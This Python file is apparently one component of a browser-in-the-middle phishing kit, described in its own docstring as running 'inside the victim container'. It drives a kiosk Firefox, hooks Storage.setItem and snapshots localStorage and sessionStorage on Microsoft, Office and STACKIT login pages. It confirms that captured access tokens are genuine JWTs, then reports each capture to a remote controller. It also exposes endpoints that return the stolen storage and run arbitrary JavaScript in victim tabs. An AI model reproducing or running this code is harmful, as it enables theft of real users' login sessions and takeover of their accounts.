#!/usr/bin/env python3
"""Persistent CDP bridge inside the victim container.

Firefox allows one active WebDriver session. Creating a session per read leaks on
slow pages and starts restart storms. This keeps one session open, watches tab
lifecycle events, snapshots relevant tabs before they disappear, and serves
reads/reloads to the controller over 127.0.0.1:9223.

Completion is pushed as a durable event to the controller; polling stays as a
reconciliation mechanism.
"""

import glob
import json
import os
import subprocess
import threading
import signal
import socket
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

import faulthandler

import websocket

PORT = 9223
TARGET_FILE = "/tmp/cf_target"     # last page seen (rewritten on every snapshot)
LANDING_FILE = "/tmp/cf_landing"   # the funnel landing, set once by the controller
PROFILE = "/home/headless/.config/mozilla/firefox/cf"
RELEVANT = ("stackit", "microsoft", "office", "live.com", "172.31.")
EAGER_HOSTS = ("login.microsoftonline.com", "login.microsoft.com",
               "login.live.com", "accounts.stackit.cloud")
TRIGGER_KEYS = {"stackit": ("stackit.portal.access_token", "access.key")}
# a finished Microsoft login redirects to the app; the auth cookies are
# httpOnly, so completion is detected by landing on one of these hosts
POST_LOGIN_HOSTS = ("office.com", "office365.com", "office.net",
                    "microsoft365.com", "cloud.microsoft")
# Runs in every document before page scripts. Storage writes are mirrored to
# the console so a fast popup that closes right after setItem() still gets
# snapshotted while the value exists.
INJECT_CSS = __CSS__
HOOK_JS = """
() => {
  if (window.__cfHook) return;
  window.__cfHook = 1;
  const orig = Storage.prototype.setItem;
  Storage.prototype.setItem = function (k, v) {
    try { orig.call(this, k, v); } catch (e) { throw e; }
    try {
      const w = (this === window.sessionStorage) ? 'ss' : 'ls';
      console.debug('CFSET|' + w + '|' + k + '|' + location.href);
    } catch (e) {}
  };
}
"""
CONTROLLER = os.environ.get("CALLBACK_URL", "").rstrip("/")
SESSION_ID = os.environ.get("SESSION_ID", "")
SESSION_TOKEN = os.environ.get("SESSION_TOKEN", "")

_lock = threading.RLock()
_restart_lock = threading.Lock()
_ws = None
_sid = None
_id = 0

_ctx = {}            # context id -> {url, ts}
_store = {}          # origin host -> {ls, ss, ts} merged across navigations
_ticks = {}          # context id -> Thread
_eval_fail = 0       # consecutive evaluate timeouts
_eval_empty = 0      # consecutive evaluates that returned no value
_last_hook = {}      # context id -> last hook-triggered snapshot
_snap_busy = set()   # context ids with an evaluate in flight
_snap_lock = threading.Lock()
_pushed = set()      # (context id, key) already emitted
_events = []         # durable events not yet confirmed by the controller
_events_lock = threading.Lock()
_q = []              # BiDi lifecycle events waiting to be handled
_q_lock = threading.Lock()
_fails = 0
_crash_reload = {}   # context id -> last crash reload
_sso_wait = {}       # context id -> (url, first_seen, reloads)


def _log(msg):
    try:
        with open("/tmp/harness.log", "a") as f:
            f.write(f"{time.time()} {msg}\n")
    except Exception:
        pass


def _note_empty_eval():
    """An evaluate that yields nothing means the realm is not usable.

    Count it like a timeout and recycle the browser when it persists.
    """
    global _eval_empty
    _eval_empty += 1
    if _eval_empty >= 4:
        _eval_empty = 0
        _log("evaluate returned nothing repeatedly, restarting browser")
        threading.Thread(target=_hard_recover, daemon=True).start()


def _reload_crashed(ctx):
    """A crashed tab keeps its URL; reload it instead of restarting the browser."""
    now = time.time()
    if now - _crash_reload.get(ctx, 0) < 20:
        return
    _crash_reload[ctx] = now
    _log(f"crash reload {ctx}")
    try:
        run("browsingContext.reload", {"context": ctx, "wait": "none"}, timeout=10)
    except Exception as e:
        _log(f"crash reload failed: {e!r}")


def _check_sso_hang(ctx, data):
    """Microsoft's silent SSO can sit on "Trying to sign you in" forever.

    Reload the tab a couple of times; the retry usually renders the form.
    """
    body = (data.get("body") or "").lower()
    if "trying to sign you in" not in body:
        _sso_wait.pop(ctx, None)
        return
    url = data.get("url", "")
    now = time.time()
    state = _sso_wait.get(ctx)
    if not state or state[0] != url:
        _sso_wait[ctx] = (url, now, 0)
        return
    if now - state[1] < 15 or state[2] >= 4:
        return
    _sso_wait[ctx] = (url, now, state[2] + 1)
    _log(f"sso hang, reload #{state[2] + 1}")
    try:
        run("browsingContext.reload", {"context": ctx, "wait": "none"}, timeout=10)
    except Exception as e:
        _log(f"sso reload failed: {e!r}")


def _reset():
    global _ws, _sid
    try:
        if _ws:
            # a wedged socket can block the close handshake forever
            _ws.settimeout(1)
    except Exception:
        pass
    try:
        if _ws:
            _ws.close()
    except Exception:
        pass
    _ws = None
    _sid = None


def _post(path, payload):
    if not CONTROLLER:
        return
    try:
        req = urllib.request.Request(
            CONTROLLER + path, data=json.dumps(payload).encode(), method="POST",
            headers={"Content-Type": "application/json",
                     "X-Session-Token": SESSION_TOKEN})
        urllib.request.urlopen(req, timeout=8).read()
    except Exception:
        pass


def _snapshot_soon(ctx, delay=0.15):
    threading.Thread(target=_delayed_snapshot, args=(ctx, delay), daemon=True).start()


def _delayed_snapshot(ctx, delay):
    time.sleep(delay)
    _snapshot(ctx)


def _snapshot(ctx):
    global _eval_empty
    if _ws is None:
        return
    with _snap_lock:
        if ctx in _snap_busy:
            _snapshot_soon(ctx)
            return
        _snap_busy.add(ctx)
    try:
        try:
            r = run("script.evaluate", {
                "expression": "(function(){function d(s){var o={};for(var i=0;i<s.length;i++){"
                              "var k=s.key(i);o[k]=s.getItem(k);}return o;}"
                              "return JSON.stringify({url:location.href,title:document.title,"
                              "body:(document.body?document.body.innerText:'').slice(0,48),"
                              "ls:d(localStorage),ss:d(sessionStorage)});})()",
                "target": {"context": ctx}, "awaitPromise": False}, timeout=5)
            v = ((r.get("result") or {}).get("result") or {}).get("value")
            if not v:
                _note_empty_eval()
                return
            _eval_empty = 0
            data = json.loads(v)
        except Exception:
            return
        host = data["url"].split("://", 1)[-1].split("/", 1)[0]
        if not any(x in host for x in RELEVANT):
            return
        crashed = ("crash" in (data.get("title") or "").lower()
                   or "tab just crashed" in (data.get("body") or "").lower())
        if crashed:
            _log(f"crashed tab {host}")
            _reload_crashed(ctx)
        else:
            _check_sso_hang(ctx, data)
        if data["url"].startswith("http"):
            try:
                open(TARGET_FILE, "w").write(data["url"])
            except OSError:
                pass
        with _lock:
            _ctx[ctx] = {"url": data["url"], "ts": time.time()}
            ent = _store.setdefault(host, {"ls": {}, "ss": {}, "ts": 0})
            ent["ls"].update(data.get("ls") or {})
            ent["ss"].update(data.get("ss") or {})
            ent["ts"] = time.time()
        if any(x in host for x in POST_LOGIN_HOSTS) and (ctx, "entra:url") not in _pushed:
            _pushed.add((ctx, "entra:url"))
            _emit(ctx, "entra", ["url"], data["url"])
        for group, keys in TRIGGER_KEYS.items():
            for k in keys:
                for store in ("ss", "ls"):
                    with _lock:
                        value = ((_store.get(host) or {}).get(store) or {}).get(k)
                    if _complete_value(k, value) and (ctx, k) not in _pushed:
                        _pushed.add((ctx, k))
                        _emit(ctx, group, [k], data["url"])
    finally:
        with _snap_lock:
            _snap_busy.discard(ctx)


def _complete_value(key, value):
    """A token key only completes the stage when its value is a real JWT.

    Without this an empty string or a placeholder under the right key would
    advance the funnel.
    """
    if not value:
        return False
    if key.endswith("access_token") or key.endswith("id_token"):
        return str(value).startswith("ey")
    return True


def _advance(ctx, delay=1.5):
    """End the login: return to the funnel and reveal the next step.

    In kiosk the login opens as a tab without a tab strip and the landing sits
    in the background where its polling is throttled. If a landing tab is still
    open we close the login tab and reload the landing (which resumes at the
    next step); otherwise we navigate the login tab back ourselves.
    """
    time.sleep(delay)
    base = _landing_target().split("?")[0]
    _log(f"advance start ctx={ctx} base={base!r}")
    if not base:
        return
    target = base + "?resume=1"
    try:
        tree = run("browsingContext.getTree", {}, timeout=5)
        ctxs = (tree.get("result") or {}).get("contexts", [])
    except Exception as e:
        _log(f"advance tree failed: {e!r}")
        ctxs = []
    _log(f"advance tree n={len(ctxs)}")
    landing = next((c for c in ctxs if c.get("url", "").startswith(base)
                    and c.get("context") != ctx), None)
    _log(f"advance landing={bool(landing)}")
    if landing:
        try:
            # navigate (not reload): re-issuing a load on a context that is
            # already navigating can block the BiDi command forever
            run("browsingContext.navigate",
                {"context": landing["context"], "url": target, "wait": "none"},
                timeout=10)
            # close every login tab (there can be more than the one that fired)
            for c in ctxs:
                url = c.get("url", "")
                # the landing tab stays; the login tab, its status redirect and
                # any other popup are closed
                if c["context"] != landing["context"] and not url.startswith(base):
                    _log(f"advance close {url[:60]}")
                    try:
                        run("browsingContext.close", {"context": c["context"]}, timeout=4)
                        _log("advance closed")
                    except Exception as e:
                        _log(f"advance close err {e!r}")
            _log("advance done")
            return
        except Exception as e:
            _log(f"advance close failed: {e!r}")
    # fall back to moving the tab that finished the login (getTree may be empty
    # if the browser is busy, so do not depend on it here)
    _log("advance navigate")
    try:
        run("browsingContext.navigate",
            {"context": ctx, "url": target, "wait": "none"}, timeout=10)
        _log("advance navigated")
    except Exception as e:
        _log(f"advance failed: {e!r}")


def _landing_target():
    for path in (LANDING_FILE, TARGET_FILE):
        try:
            value = open(path).read().strip()
        except OSError:
            continue
        if value.startswith("http"):
            return value
    return ""


def _emit(ctx, group, keys, url):
    ev = {"kind": "verification_complete", "group": group, "keys": keys,
          "url": url, "ts": time.time()}
    with _events_lock:
        _events.append(ev)
    _post(f"/api/sessions/{SESSION_ID}/event", ev)
    # ask the controller to refresh its cache immediately as well
    _post(f"/api/sessions/{SESSION_ID}/changed", {"kinds": ["storage"]})
    threading.Thread(target=_advance, args=(ctx,), daemon=True).start()


def _ticker(ctx):
    n = 0
    # let a freshly attached/created document finish loading first
    time.sleep(1.5)
    while True:
        n += 1
        if n % 8 == 0 and not _alive(ctx):
            return
        _snapshot(ctx)
        time.sleep(0.75)


def _alive(ctx):
    try:
        tree = run("browsingContext.getTree", {})
        return any(c.get("context") == ctx
                   for c in (tree.get("result") or {}).get("contexts", []))
    except Exception:
        return True


def _ensure_tick(ctx):
    with _lock:
        if ctx in _ticks and _ticks[ctx].is_alive():
            return
        t = threading.Thread(target=_ticker, args=(ctx,), daemon=True)
        t.start()
        _ticks[ctx] = t


def _on_event(m):
    with _q_lock:
        _q.append(m)


def _handle_event(m):
    method = m.get("method")
    params = m.get("params") or {}
    ctx = params.get("context")
    if not ctx and method == "log.entryAdded":
        ctx = (params.get("source") or {}).get("context")
    if not ctx:
        return
    if method == "browsingContext.contextCreated":
        info = params.get("info") or {}
        with _lock:
            _ctx.setdefault(ctx, {"url": info.get("url", ""), "ls": {}, "ss": {},
                                  "ts": time.time()})
        _ensure_tick(ctx)
    elif method == "browsingContext.navigationStarted":
        with _lock:
            _pushed.difference_update({x for x in _pushed if x[0] == ctx})
        _ensure_tick(ctx)
        _snapshot(ctx)
    elif method == "browsingContext.contextDestroyed":
        _snapshot(ctx)
        with _lock:
            _ticks.pop(ctx, None)
            _last_hook.pop(ctx, None)
    elif method == "log.entryAdded":
        text = params.get("text") or ""
        if not text.startswith("CFSET|"):
            return
        # trigger keys snapshot at once; other writes are coalesced
        hot = any(k in text for keys in TRIGGER_KEYS.values() for k in keys)
        now = time.time()
        if hot or now - _last_hook.get(ctx, 0) > 0.3:
            _last_hook[ctx] = now
            _log(f"cset {ctx} {text[-70:]}")
            _snapshot(ctx)


def _event_worker():
    while True:
        with _q_lock:
            m = _q.pop(0) if _q else None
        if m is None:
            time.sleep(0.1)
            continue
        try:
            _handle_event(m)
        except Exception:
            pass


def _current_target():
    for path in glob.glob("/proc/[0-9]*/cmdline"):
        try:
            parts = open(path, "rb").read().split(b"\0")
        except OSError:
            continue
        args = [x.decode("utf-8", "ignore") for x in parts if x]
        if any("firefox-bin" in a or a.endswith("/firefox") for a in args):
            for a in args:
                if a.startswith("http"):
                    return a
    return "about:blank"


def _restart_browser():
    """Recover from a leaked/stale session by restarting the browser.

    Serialised: concurrent callers must not kill each other's fresh browser.
    """
    if not _restart_lock.acquire(blocking=False):
        for _ in range(120):
            if not _restart_lock.locked():
                return
            time.sleep(1)
        return
    try:
        _do_restart_browser()
    finally:
        _restart_lock.release()


def _do_restart_browser():
    target = _current_target()
    if target in ("", "about:blank"):
        try:
            saved = open(TARGET_FILE).read().strip()
            if saved.startswith("http"):
                target = saved
        except OSError:
            pass
    else:
        try:
            open(TARGET_FILE, "w").write(target)
        except OSError:
            pass
    subprocess.run(["pkill", "-9", "-f", "/usr/lib/firefox/firefox"])
    for _ in range(40):
        if subprocess.run(["pgrep", "-f", "/usr/lib/firefox/firefox"],
                          stdout=subprocess.DEVNULL).returncode != 0:
            break
        time.sleep(0.5)
    # the old listener can still accept for a moment after the kill; wait until
    # the port is really closed or the new browser looks dead on arrival
    for _ in range(30):
        try:
            socket.create_connection(("127.0.0.1", 9222), 1).close()
        except OSError:
            break
        time.sleep(0.5)
    time.sleep(1)
    try:
        os.makedirs(PROFILE, exist_ok=True)
    except OSError:
        pass
    env = dict(os.environ, DISPLAY=":1")
    proc = subprocess.Popen(
        ["firefox", "-remote-allow-system-access", "--no-remote",
         "--profile", PROFILE, "--remote-debugging-port=9222", target, "--kiosk"],
        env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        start_new_session=True)
    # never kill a browser that is still binding its port: under emulation a
    # cold start can take a minute and the old 10 s sleep caused a kill loop
    if not _wait_port(proc, 120):
        _log("browser did not open its debug port")


def _connect():
    global _ws, _sid, _fails
    # Serialise: the worker thread and command threads used to race and the
    # loser's failed session.new killed the browser the winner just used.
    with _lock:
        if _ws is not None:
            return
        _connect_locked()


def _connect_locked():
    global _ws, _sid, _fails
    while True:
        try:
            ws = websocket.create_connection("ws://127.0.0.1:9222/session",
                                             timeout=30, suppress_origin=True)
            ws.settimeout(40)
            global _id
            _id += 1
            ws.send(json.dumps({"id": _id, "method": "session.new",
                                "params": {"capabilities": {}}}))
            while True:
                r = json.loads(ws.recv())
                if r.get("id") == _id:
                    break
            sid = (r.get("result") or {}).get("sessionId")
            if not sid:
                raise RuntimeError(r.get("error") or "no session")
            _fails = 0
            with _lock:
                _ws, _sid = ws, sid
            try:
                run("session.subscribe", {"events": [
                    "browsingContext.contextCreated",
                    "browsingContext.contextDestroyed",
                    "browsingContext.navigationStarted",
                    "log.entryAdded"]})
            except Exception:
                pass
            try:
                run("script.addPreloadScript", {"functionDeclaration": HOOK_JS})
            except Exception as e:
                _log(f"preload script failed: {e!r}")
            tree = run("browsingContext.getTree", {})
            ctxs = [c for c in (tree.get("result") or {}).get("contexts", [])
                    if c.get("context")]
            for c in ctxs:
                _ensure_tick(c["context"])
                _snapshot_soon(c["context"], 2.0)
                # the document may predate our preload hook, so storage writes
                # would be invisible; reload our own pages once after attaching
                url = c.get("url", "")
                if "172.31." in url or "step/" in url:
                    try:
                        run("browsingContext.reload",
                            {"context": c["context"], "wait": "none"}, timeout=10)
                    except Exception:
                        pass
            if ctxs and all("about:" in c.get("url", "") for c in ctxs):
                try:
                    saved = open(TARGET_FILE).read().strip()
                except OSError:
                    saved = ""
                if saved.startswith("http"):
                    run("browsingContext.navigate",
                        {"context": ctxs[0]["context"], "url": saved,
                         "wait": "none"}, timeout=10)
            return
        except Exception as e:
            _fails += 1
            _log(f"connect failed ({_fails}): {e!r}")
            if _fails >= 2:
                _fails = 0
                _log("restarting browser")
                _restart_browser()
            else:
                time.sleep(1)


def _cmd(method, params, timeout=None):
    global _id
    _id += 1
    ws = _ws
    deadline = time.time() + (timeout or 40)
    ws.send(json.dumps({"id": _id, "method": method, "params": params}))
    while True:
        r = json.loads(ws.recv())
        if r.get("id") == _id:
            return r
        if r.get("method"):
            _on_event(r)
        # a busy event stream keeps resetting the socket timeout, so also
        # enforce a wall-clock deadline for the command itself
        if time.time() > deadline:
            raise websocket.WebSocketTimeoutException("command deadline")


def run(method, params, timeout=None):
    """Send a BiDi command.

    ``timeout`` bounds the websocket read so a snapshot on a page that is
    mid-navigation cannot freeze the whole bridge. A read timeout is not
    automatically fatal: the session is probed before tearing it down.
    """
    global _eval_fail
    with _lock:
        for attempt in (1, 2):
            ws = _ws
            try:
                if ws is None:
                    _connect()
                    ws = _ws
                old = ws.gettimeout()
                if timeout:
                    ws.settimeout(timeout)
                try:
                    r = _cmd(method, params, timeout)
                    if method == "script.evaluate":
                        _eval_fail = 0
                    return r
                finally:
                    try:
                        ws.settimeout(old)
                    except Exception:
                        pass
            except websocket.WebSocketTimeoutException as e:
                _log(f"run {method} timed out: {e!r}")
                if attempt == 2:
                    if method == "script.evaluate":
                        _eval_fail += 1
                        if _eval_fail >= 3:
                            _eval_fail = 0
                            _log("evaluate wedged, restarting browser")
                            threading.Thread(target=_hard_recover, daemon=True).start()
                    raise
                if not _probe():
                    _reset()
                elif method == "script.evaluate":
                    # a page that is still settling often answers on the second try
                    time.sleep(1)
            except (websocket.WebSocketConnectionClosedException, OSError) as e:
                # transport died: the server-side session may be gone too
                _log(f"run {method} transport failed: {e!r}")
                _reset()
                if attempt == 2:
                    raise
            except Exception as e:
                # command-level error: keep the session intact, just retry once
                _log(f"run {method} failed: {e!r}")
                if attempt == 2:
                    raise
        raise RuntimeError("cdp failed")


def _hard_recover():
    time.sleep(0.3)
    _reset()
    _restart_browser()


def _wait_port(proc=None, timeout=120):
    end = time.time() + timeout
    while time.time() < end:
        if proc is not None and proc.poll() not in (None, 0):
            return False
        try:
            socket.create_connection(("127.0.0.1", 9222), 1).close()
            return True
        except OSError:
            time.sleep(1)
    return False


def _probe():
    """Cheap liveness check after a read timeout."""
    ws = _ws
    if ws is None:
        return False
    try:
        ws.settimeout(3)
        _cmd("browsingContext.getTree", {})
        return True
    except Exception:
        return False
    finally:
        try:
            ws.settimeout(40)
        except Exception:
            pass


def _inject(ctx, host):
    """Install the readability stylesheet, including inside shadow roots.

    The Microsoft sign-in UI is built from web components; a plain
    document-level stylesheet never reaches their shadow DOM, which is why the
    password step stayed white-on-white.
    """
    if not INJECT_CSS or not any(x in host for x in EAGER_HOSTS):
        return
    js = (
        "(function(){"
        "var css=__CSS__;"
        "function add(root){if(!root||root.__cfFix)return;root.__cfFix=1;"
        "var s=document.createElement('style');s.textContent=css;"
        "(root.head||root).appendChild(s);}"
        "add(document);"
        "function deep(root){var a=root.querySelectorAll('*');"
        "for(var i=0;i<a.length;i++){if(a[i].shadowRoot){add(a[i].shadowRoot);"
        "deep(a[i].shadowRoot);}}}"
        "function frames(root){var f=root.querySelectorAll('iframe');"
        "for(var i=0;i<f.length;i++){try{var d=f[i].contentDocument;"
        "if(d){add(d);deep(d);frames(d);}}catch(e){}}}"
        "function sweep(){deep(document);frames(document);}"
        "sweep();"
        "if(!window.__cfMO){var t=null;window.__cfMO=new MutationObserver(function(){"
        "if(t)return;t=setTimeout(function(){t=null;sweep();},400);});"
        "window.__cfMO.observe(document.documentElement,{childList:true,subtree:true});}"
        "})()"
    )
    run("script.evaluate", {
        "expression": js.replace("__CSS__", "__CSS__"),
        "target": {"context": ctx}, "awaitPromise": False}, timeout=4)


def state():
    if _ws is None:
        return {"notready": True}
    tree = run("browsingContext.getTree", {}, timeout=5)
    contexts = (tree.get("result") or {}).get("contexts", [])
    out = {}
    seen = set()
    for c in contexts:
        url, ctx = c.get("url", ""), c.get("context")
        if not ctx:
            continue
        seen.add(ctx)
        host = url.split("://", 1)[-1].split("/", 1)[0]
        if not any(x in host for x in RELEVANT):
            out[url] = {}
            continue
        with _lock:
            ent = dict(_store.get(host) or {})
        out[url] = {"ls": ent.get("ls") or {}, "ss": ent.get("ss") or {}}
        if time.time() - (ent.get("ts") or 0) > 2:
            _snapshot_soon(ctx)
        try:
            _inject(ctx, host)
        except Exception:
            pass
    # closed tabs: keep their last known URL (popups often die before the next poll)
    with _lock:
        cached = dict(_ctx)
        store = {o: dict(v) for o, v in _store.items()}
    for ctx, snap in cached.items():
        if ctx in seen:
            continue
        url = snap.get("url", "")
        host = url.split("://", 1)[-1].split("/", 1)[0]
        if any(x in host for x in RELEVANT):
            ent = store.get(host) or {}
            out[url] = {"ls": ent.get("ls") or {}, "ss": ent.get("ss") or {}}
    # origins that were captured before the tab navigated away or closed
    for origin, ent in store.items():
        if not ent.get("ls") and not ent.get("ss"):
            continue
        if any(o.split("://", 1)[-1].split("/", 1)[0] == origin for o in out):
            continue
        out[origin] = {"ls": ent.get("ls") or {}, "ss": ent.get("ss") or {}}
    # `tabs` also carries closed contexts (their storage must survive); `live`
    # is the set of contexts that still exist right now
    return {"tabs": out, "live": [c.get("url", "") for c in contexts]}


def reload(target):
    if _ws is None:
        return "notready"
    tree = run("browsingContext.getTree", {})
    contexts = (tree.get("result") or {}).get("contexts", [])
    hit = next((c for c in contexts if c.get("url", "").startswith(target)), None)
    if hit:
        run("browsingContext.reload", {"context": hit["context"], "wait": "none"}, timeout=10)
        return "reloaded"
    landing = next((c for c in contexts
                    if "172.31." in c.get("url", "") or "step/" in c.get("url", "")), None)
    if landing is None and contexts:
        landing = contexts[0]
    if landing:
        run("browsingContext.navigate", {"context": landing["context"], "url": target})
        return "navigated"
    return "none"


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _json(self, code, payload):
        body = json.dumps(payload).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        u = urlparse(self.path)
        if u.path == "/health":
            return self._json(200, {"ready": _ws is not None})
        if u.path == "/events":
            with _events_lock:
                evs = list(_events)
            return self._json(200, {"events": evs})
        if u.path == "/state":
            try:
                return self._json(200, state())
            except Exception as e:
                return self._json(503, {"error": str(e)})
        if u.path == "/eval":
            q = parse_qs(u.query)
            expr = (q.get("expr") or [""])[0]
            host = (q.get("host") or [""])[0]
            try:
                tree = run("browsingContext.getTree", {})
                allc = (tree.get("result") or {}).get("contexts", [])
                if host:
                    ctxs = [c for c in allc if host in c.get("url", "")]
                else:
                    ctxs = [c for c in allc
                            if "172.31." in c.get("url", "") or "step/" in c.get("url", "")]
                if not ctxs:
                    return self._json(409, {"error": "no page",
                                            "urls": [c.get("url") for c in allc]})
                r = {}
                for attempt in range(3):
                    r = run("script.evaluate", {"expression": expr,
                                                "target": {"context": ctxs[0]["context"]},
                                                "awaitPromise": False}, timeout=10)
                    if "System access" in str(r.get("message") or ""):
                        r = run("script.evaluate", {"expression": expr,
                                                    "awaitPromise": False}, timeout=10)
                    if ((r.get("result") or {}).get("result") or {}).get("type") != "undefined":
                        break
                    time.sleep(0.7)
                res = (r.get("result") or {}).get("result") or {}
                payload = {"value": res.get("value")}
                if res.get("type") == "exception" or r.get("type") == "error":
                    payload["raw"] = str(res or r)[:300]
                return self._json(200, payload)
            except Exception as e:
                return self._json(503, {"error": str(e)})
        if u.path == "/screenshot":
            q = parse_qs(u.query)
            host = (q.get("host") or [""])[0]
            try:
                tree = run("browsingContext.getTree", {}, timeout=5)
                allc = (tree.get("result") or {}).get("contexts", [])
                hits = [c for c in allc if host and host in c.get("url", "")]
                if not hits:
                    return self._json(409, {"error": "no page"})
                r = run("browsingContext.captureScreenshot",
                        {"context": hits[0]["context"]}, timeout=20)
                return self._json(200, {"data": (r.get("result") or {}).get("data", "")})
            except Exception as e:
                return self._json(503, {"error": str(e)})
        if u.path == "/navigate":
            q = parse_qs(u.query)
            target = (q.get("url") or [""])[0]
            host = (q.get("host") or [""])[0]
            try:
                tree = run("browsingContext.getTree", {}, timeout=5)
                allc = (tree.get("result") or {}).get("contexts", [])
                hits = [c for c in allc if host and host in c.get("url", "")]
                for c in hits:
                    run("browsingContext.navigate",
                        {"context": c["context"], "url": target, "wait": "none"}, timeout=10)
                return self._json(200, {"moved": len(hits)})
            except Exception as e:
                return self._json(503, {"error": str(e)})
        if u.path == "/reload":
            target = (parse_qs(u.query).get("target") or [""])[0]
            try:
                return self._json(200, {"result": reload(target)})
            except Exception as e:
                return self._json(503, {"error": str(e)})
        return self._json(404, {"error": "not found"})


def _worker():
    while True:
        if _ws is None:
            try:
                _connect()
            except Exception:
                time.sleep(1)
        time.sleep(0.5)


if __name__ == "__main__":
    faulthandler.register(signal.SIGUSR1)
    threading.Thread(target=_event_worker, daemon=True).start()
    threading.Thread(target=_worker, daemon=True).start()
    ThreadingHTTPServer(("127.0.0.1", PORT), Handler).serve_forever()
